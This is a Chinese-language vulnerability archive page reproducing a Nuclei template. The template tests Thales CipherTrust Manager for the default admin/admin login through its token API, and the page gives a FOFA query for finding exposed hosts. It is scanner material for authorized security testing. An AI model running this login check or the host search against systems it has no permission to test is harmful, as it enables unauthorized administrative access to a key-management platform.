---
title: 'ciphertrust-default-login: Ciphertrust - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ciphertrust
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/ciphertrust-default-login.yaml
biupoc_url: https://poc.biu.life/ti/bqGRHr2jjN6q7azUFIAGciE7JCCNDhqyHyvjBp0Dr9IlWt-sccNPgwPqZaCOL8_Qs5Tf2VkSyfXAG0ua6b5v
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/others/ciphertrust-default-login.yaml
- https://thalesdocs.com/ctp/cm/2.3/get_started/deployment/initial-password/index.html
- https://docs-cybersec.thalesgroup.com/bundle/v2.19-cdsp-cm/page/get_started/deployment/initial-password/index.html
- https://thalesdocs.com/ctp/cm/2.9/admin/cm_admin/changing-passwords/index.html
- https://github.com/SleepingBag945/dddd/releases
- https://thalesdocs.com/ctp/cm/2.16/admin/cm_admin/changing-passwords/index.html
---

# ciphertrust-default-login: Ciphertrust - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bqGRHr2jjN6q7azUFIAGciE7JCCNDhqyHyvjBp0Dr9IlWt-sccNPgwPqZaCOL8_Qs5Tf2VkSyfXAG0ua6b5v) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ciphertrust
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Attackers can control the entire platform through the default password （initpass） vulnerability, and use administrator privileges to operate core functions.

## PoC

```yaml
id: ciphertrust-default-login

info:
  name: Ciphertrust - Default Login
  author: SleepingBag945
  severity: high
  description: |
    Attackers can control the entire platform through the default password （initpass） vulnerability, and use administrator privileges to operate core functions.
  reference:
    - https://www.thalesdocs.com/ctp/cm/2.6/get_started/deployment/initial-password/index.html#:~:text=The%20username%20of%20the%20initial,to%20%22admin%22%20in%20lowercase.
  metadata:
    verified: true
    max-request: 1
    fofa-query: cert="Ciphertrust" || fid="yHV5+ZZGMu0="
  tags: default-login,ciphertrust,vuln

http:
  - raw:
      - |
        POST /api/v1/auth/tokens/  HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"username":"{{username}}","connection":"local_account","password":"{{password}}","grant_type":"password","refresh_token_revoke_unused_in":30,"cookies":true,"labels":["web-ui"]}

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin
    host-redirects: true
    matchers:
      - type: dsl
        dsl:
          - 'status_code_1 == 401'
          - 'contains(body_1,"code") && contains(body_1,"message\":\"Password change required")'
        condition: and
# digest: 490a00463044022079a90fad229a69318102d98dd26652898993d5b06ab9d8bc9df058375885d10e02207be521a79c3da3a095fafb5194df3d890c7982d2518fc5bb3c93771ebc34e4e9:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_ciphertrust-default-login-ciphertrust-default-login.yaml`](../../pocs/2025/2025_ciphertrust-default-login-ciphertrust-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/ciphertrust-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/others/ciphertrust-default-login.yaml
- https://thalesdocs.com/ctp/cm/2.3/get_started/deployment/initial-password/index.html
- https://docs-cybersec.thalesgroup.com/bundle/v2.19-cdsp-cm/page/get_started/deployment/initial-password/index.html
- https://thalesdocs.com/ctp/cm/2.9/admin/cm_admin/changing-passwords/index.html
- https://github.com/SleepingBag945/dddd/releases
- https://thalesdocs.com/ctp/cm/2.16/admin/cm_admin/changing-passwords/index.html
